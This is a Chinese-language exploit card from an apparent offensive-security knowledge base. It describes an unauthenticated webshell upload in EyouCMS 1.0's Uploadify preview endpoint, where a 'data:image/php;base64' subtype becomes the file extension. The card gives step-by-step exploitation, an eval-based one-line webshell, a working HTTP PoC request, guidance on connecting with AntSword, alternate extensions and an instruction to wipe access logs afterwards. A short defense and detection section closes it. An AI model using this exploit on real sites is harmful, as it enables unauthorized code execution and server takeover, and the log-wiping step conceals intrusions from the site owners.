---
id: web-generic-file-upload-eyoucms-uploadify-preview-data-uri-subtype-php
title: EyouCMS Uploadify preview 直读 php://input：data:image/php;base64 的 MIME 子类型被拼成 .php 后缀写入 preview/ getshell
type: scenario
domain: web
path: web/generic/file-upload
technique: eyoucms-uploadify-preview-data-uri-mime-subtype-php
tags:
- php
- eyoucms
- thinkphp
- file-upload
- data-uri
- mime-type
- php-input
- webshell
- rce
- unauthenticated
cve: []
severity: critical
confidence: high
affected_versions: eyoucms 1.0（原文标注）
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1087
  verified_at: '2026-12-12T19:10:13+08:00'
  notes: 已对照原文全文与17张图核对；uploadify preview 直读php://input、data:image/php;base64 子类型拼后缀、md5(base64)文件名、响应回显URL均与原文一致；原文声明版本过老未实测，基于源码分析，卡内已注明；与既有通用data URI卡的差异为产品入口与原始body读取方式，--force理由成立；无比赛名与泄漏字段
url: /docs/web/generic/file-upload/web-generic-file-upload-eyoucms-uploadify-preview-data-uri-subtype-php/
draft: false
kb_aliases:
- eyoucms 前台 getshell
- eyoucms Uploadify preview
- Uploadify preview 任意文件写入
- data:image/php;base64
- MIME 子类型当扩展名
- php://input 图片 base64 上传
- preview 目录写 php
---

## 一句话结论

EyouCMS 1.0 前台的图片预览接口 `/index.php/api/Uploadify/preview` 用 `file_get_contents('php://input')` 读取原始请求体，再用正则 `data:image/(\w+);base64,(.*)` 取出 MIME 子类型当作文件后缀；把子类型写成 `php`（即 `data:image/php;base64,<木马base64>`）即可让服务端把 base64 解码后的任意 PHP 代码写入 `preview/<md5>.<子类型>`，匿名访问该文件即 getshell。

## 原理

- **入口取原始 body**：`application/api/controller/Uploadify.php` 的 `preview()` 先 `$src = file_get_contents('php://input')`，即整段请求体（不受表单字段名/Content-Type 约束）直接进入正则匹配，正则只要求形如 `data:image/<子类型>;base64,<数据>`。
- **子类型即后缀**：`$type = $matches[1]` 来自用户输入；代码只做了一处归一化 `if ($type === 'jpeg') { $type = 'jpg'; }`，没有任何白名单。子类型 `php` 满足 `\w+`，于是 `$filename = md5($base64).".$type"` 生成 `<md5>.php`，`file_put_contents($filePath, base64_decode($base64))` 把解码内容原样写入 `$DIR/preview/`。
- **为什么能执行**：`preview/` 位于 Web 根内且 Web 服务器按 `.php` 后缀交给 PHP 解析；写入内容完全由攻击者 base64 控制，因此落盘即被解析，形成无鉴权 webshell。响应的 JSON 里直接回显 `preview/<filename>` 的完整 URL，攻击者无需猜文件名。
- **文件名可预测但无影响**：文件名是 `md5(base64内容)`，同一 payload 重复提交会命中 `file_exists` 分支直接返回已有路径；响应本身就会告知路径，不存在盲写问题。
- **与“限制只能传图片”的设计偏差**：开发者想用 `data:image/...;base64` 前缀把输入限定为图片，但把“客户端声明的 MIME 子类型”当成可信后缀，且未校验解码内容是否为真实图片——这是“信任客户端声明类型”的典型错误。
- **原文状态**：文章判断版本过老未搭环境复现，漏洞代码与数据流已在文中完整给出；本卡基于源码分析，未在目标上实测。

## 触发条件

- 目标为存在该 `Api/Uploadify::preview` 接口的 EyouCMS（原文标注 1.0，其他版本需核对同名接口与正则）。
- 接口可从网络匿名访问，`preview/` 目录存在且 Web 进程可写。
- Web 服务器按 `.php` 解析该目录中的文件（Apache+mod_php、PHP-FPM 常见配置）。
- PHP 可读取 `php://input`（普通 POST 请求体即可），`file_put_contents`、`base64_decode` 未被禁用。

## 利用步骤

1. 构造 payload：`data:image/php;base64,` 后接一句话木马（如 `<?php eval($_POST['movx']);?>` 或 `<?php phpinfo();?>`) 的 base64。
2. 以 POST 方式把整段 payload 作为原始请求体发送到 `http://target/index.php/api/Uploadify/preview`（Content-Type 任意，代码读的是 `php://input`）。
3. 从响应 JSON 的 `result` 字段取回 `preview/<md5>.php` 的 URL。
4. 访问该 URL：若载荷为 `phpinfo` 直接看到 PHP 信息页；若为一句话，用蚁剑等工具以对应参数（如 `movx`）连接获取命令执行。
5. 清理写入的 webshell 与访问日志，恢复初始状态。

## PoC

```http
POST /index.php/api/Uploadify/preview HTTP/1.1
Host: target
Content-Type: application/octet-stream

data:image/php;base64,PD9waHAgcGhwaW5mbygpOz8+
```

```text
# base64 解码内容为: <?php phpinfo();?>
# 响应示例:
{"jsonrpc":"2.0","result":"http://target/preview/<md5>.php","id":"id"}
```

后续访问 `http://target/preview/<md5>.php` 即执行；把 payload 换成一句话木马 base64 并配合蚁剑连接即可稳定控制。

## 变体与关联

- 子类型可换成目标环境会解析的其它后缀：`phtml`、`php5`、`php7` 等（取决于 Web 服务器配置）；`\w+` 不含 `+`、`.`，`svg+xml` 之类不会匹配。
- 若目标对后缀做了白名单但允许 `jpg`，可用图片马 + 解析漏洞/文件包含二次利用（见 `web/php/file-inclusion` 相关卡）。
- 同模式通用手法见 `[[web-generic-file-upload-base64-data-uri-subtype-php-webshell]]`（匿名 uploadbase64.php 的 `imgbase64` 参数版本）与 `[[web-generic-file-upload-base64-data-uri-extension-jsp]]`（JSP 版本）；本卡差异在于入口为 EyouCMS 的 `Uploadify/preview`、直接读 `php://input` 原始体、文件名用 `md5(base64内容)` 且唯一归一化分支只处理 `jpeg→jpg`。
- 若接口加了登录校验或对子类型做白名单，则需转而寻找其它上传点。

## 检测与防御

- 修复：对 `$type` 使用严格白名单（`in_array($type, ['jpg','png','jpeg','gif'], true)`），按 `finfo`/`getimagesize` 的真实类型映射后缀，不要用客户端声明的子类型。
- 加固：上传文件用服务端随机名并强制安全后缀；`preview/` 目录移出 Web 根或禁止执行 PHP（Apache `php_admin_flag engine off`、Nginx 不把该路径交给 PHP-FPM）。
- 检测：请求体出现 `data:image/php`、`data:image/phtml` 等非图片子类型；`preview/` 目录新增 `.php` 文件及其访问日志；对 `Uploadify/preview` 接口的异常原始 body 请求。
